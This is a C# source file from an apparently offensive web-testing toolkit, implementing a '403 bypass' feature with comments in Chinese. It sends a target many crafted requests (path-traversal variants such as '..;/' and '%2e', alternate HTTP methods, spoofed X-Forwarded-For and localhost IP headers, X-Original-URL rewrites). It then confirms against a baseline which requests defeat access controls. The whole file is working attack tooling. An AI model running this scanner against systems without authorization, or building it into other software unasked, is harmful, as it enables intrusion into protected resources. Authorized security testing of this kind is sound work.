using System.Security.Cryptography;
using PlutoxShell.Builtin.Native.Infrastructure;

namespace PlutoxShell.Builtin.Native.Features.Recon;

/// <summary>403 绕过检测：路径变体、HTTP 方法、IP 与重写头均在进程内生成，并对命中结果做基线确认。</summary>
public sealed class Bypass403Feature : INativeFeature
{
    private static readonly string[] IpHeaders = ["X-Custom-IP-Authorization", "X-Forwarded-For", "X-Forward-For", "X-Remote-IP", "X-Originating-IP", "X-Remote-Addr", "X-Client-IP", "X-Real-IP"];
    private static readonly string[] IpValues = ["localhost", "localhost:80", "localhost:443", "127.0.0.1", "127.0.0.1:80", "127.0.0.1:443", "2130706433", "0x7F000001", "0177.0000.0000.0001", "0", "127.1", "10.0.0.0", "10.0.0.1", "172.16.0.0", "172.16.0.1", "192.168.1.0", "192.168.1.1"];
    private static readonly string[] Trailings = ["/", "..;/", "/..;/", "%20", "%09", "%00", ".json", ".css", ".html", "?", "??", "???", "?testparam", "#", "#test", "/."];
    private static readonly HttpMethod[] Methods = [HttpMethod.Post, HttpMethod.Put, HttpMethod.Patch, HttpMethod.Options, HttpMethod.Trace, HttpMethod.Head];
    private static readonly string[] ExtraHeaders = ["X-Forwarded-Host", "X-Host", "X-Forwarded-Prefix"];
    public string Id => "bypass403";

    public static IReadOnlyList<string> CreatePaths(string path)
    {
        if (!path.StartsWith('/')) path = "/" + path;
        var list = new List<string> { path, "/" + path + "//", "/." + path + "/./", "/%2e" + path };
        list.AddRange(Trailings.Select(trailing => path + trailing));
        return list.Distinct(StringComparer.Ordinal).ToArray();
    }

    public async Task<NativeScanResult> ExecuteAsync(NativeScanRequest request, NativeExecutionContext context, CancellationToken cancellationToken)
    {
        var input = NativeHttp.Url(request.Target);
        var path = request.Option("path", input.AbsolutePath);
        if (string.IsNullOrWhiteSpace(path)) path = "/";
        if (!path.StartsWith('/')) path = "/" + path;
        var root = input.GetLeftPart(UriPartial.Authority).TrimEnd('/');
        var timeout = request.OptionInt("timeout", 10);

        var attempts = new List<(string Kind, string Url, Dictionary<string, string>? Headers, HttpMethod Method)>
        {
            ("基础POST", root + path, null, HttpMethod.Post),
        };
        attempts.AddRange(CreatePaths(path).Select(item => ("路径变体", root + item, (Dictionary<string, string>?)null, HttpMethod.Get)));
        attempts.AddRange(Methods.Select(method => ("方法绕过", root + path, (Dictionary<string, string>?)null, method)));
        attempts.AddRange(IpHeaders.SelectMany(header => IpValues.Select(value => ("伪造Header", root + path,
            (Dictionary<string, string>?)new Dictionary<string, string> { [header] = value }, HttpMethod.Get))));
        attempts.Add(("路径重写", root, (Dictionary<string, string>?)new Dictionary<string, string> { ["X-Original-URL"] = path }, HttpMethod.Get));
        attempts.Add(("路径重写", root, (Dictionary<string, string>?)new Dictionary<string, string> { ["X-Rewrite-URL"] = path }, HttpMethod.Get));
        attempts.AddRange(ExtraHeaders.Select(header => ("伪造Header", root + path,
            (Dictionary<string, string>?)new Dictionary<string, string> { [header] = path }, HttpMethod.Get)));
        attempts.Add(("伪造Header", root + path, (Dictionary<string, string>?)new Dictionary<string, string> { ["Referer"] = root + path }, HttpMethod.Get));

        var baseline = await ProbeAsync(root + path, cancellationToken).ConfigureAwait(false);
        var probeToken = Guid.NewGuid().ToString("N")[..10];
        var soft = await ProbeAsync($"{root}/{probeToken}-{probeToken}", cancellationToken).ConfigureAwait(false);
        var baselineHash = baseline is null ? "" : Hash(baseline);
        var softHash = soft?.StatusCode is 200 or 201 or 204 ? Hash(soft) : "";
        if (baseline is not null)
            context.Log($"基线：HTTP {baseline.StatusCode} · {baseline.Length} 字节" + (softHash.Length > 0 ? "；检测到通配响应" : ""));
        Step(context, $"基线探测完成，共 {attempts.Count} 个变体");

        var result = new NativeScanResult();
        var outputLines = new List<string>();
        var count = 0;
        foreach (var attempt in attempts)
        {
            cancellationToken.ThrowIfCancellationRequested();
            string line;
            try
            {
                var response = await NativeHttp.SendAsync(attempt.Url, attempt.Method, attempt.Headers,
                    timeoutSeconds: timeout, cancellationToken: cancellationToken).ConfigureAwait(false);
                var header = attempt.Headers is null ? "" : string.Join("; ", attempt.Headers.Select(x => $"{x.Key}: {x.Value}"));
                var hash = Hash(response);
                var softLike = softHash.Length > 0 && hash == softHash;
                var sameAsBaseline = baselineHash.Length > 0 && hash == baselineHash;
                var accessible = response.StatusCode is 200 or 201 or 204 && !softLike;
                var confirmed = accessible && !sameAsBaseline;
                line = $"{attempt.Method} ({attempt.Kind}) --> {attempt.Url} | {(header.Length > 0 ? $"Header: {header} | " : "")}状态码: {response.StatusCode} | 响应大小: {response.Length} bytes";
                var status = confirmed ? "success" : accessible ? "warning" : response.StatusCode is 403 or 404 or >= 500 ? "warning" : "info";
                if (softLike) line += " | 通配响应";
                result.Records.Add(new NativeScanRecord
                {
                    Title = attempt.Kind, Value = attempt.Url, Status = status,
                    Detail = $"HTTP {response.StatusCode} · {response.Length} 字节" + (header.Length > 0 ? $" · {header}" : "") + (softLike ? " · 与通配响应一致" : ""),
                    Data =
                    {
                        ["status"] = response.StatusCode.ToString(), ["kind"] = attempt.Kind, ["header"] = header,
                        ["confirmed"] = confirmed.ToString(), ["soft404"] = softLike.ToString(),
                    },
                });
                if (confirmed)
                    context.Log($"绕过确认：{attempt.Kind} {attempt.Url} {header}", "success");
            }
            catch (OperationCanceledException) when (cancellationToken.IsCancellationRequested) { throw; }
            catch (Exception error) when (error is HttpRequestException or IOException or InvalidOperationException)
            {
                line = $"{attempt.Method} ({attempt.Kind}) --> {attempt.Url} | 请求失败: {error.Message}";
                if (request.Debug) result.Records.Add(new NativeScanRecord { Title = attempt.Kind, Value = attempt.Url, Status = "error", Detail = error.Message });
            }
            outputLines.Add(line);
            count++;
            context.Progress(count * 100 / attempts.Count, $"403 变体验证 {count}/{attempts.Count}");
        }
        var file = await NativeOutput.WriteTextAsync(request, context, "bypass403", ".txt", outputLines, cancellationToken).ConfigureAwait(false);
        result.Files.Add(file);
        var confirmedCount = result.Records.Count(x => x.Status == "success");
        result.Summary = $"已验证 {attempts.Count} 个请求变体，确认 {confirmedCount} 个绕过（已排除通配响应），另 {result.Records.Count(x => x.Status == "warning")} 个可疑响应";
        return result;
    }

    private static async Task<NativeHttpResponse?> ProbeAsync(string url, CancellationToken cancellationToken)
    {
        try
        {
            return await NativeHttp.SendAsync(url, HttpMethod.Get, timeoutSeconds: 10, cancellationToken: cancellationToken).ConfigureAwait(false);
        }
        catch (OperationCanceledException) when (cancellationToken.IsCancellationRequested) { throw; }
        catch (Exception error) when (error is HttpRequestException or IOException or InvalidOperationException)
        {
            return null;
        }
    }

    private static string Hash(NativeHttpResponse response) => Convert.ToHexString(SHA256.HashData(response.Body));

    private static void Step(NativeExecutionContext context, string message) => context.Log(message, "info");
}
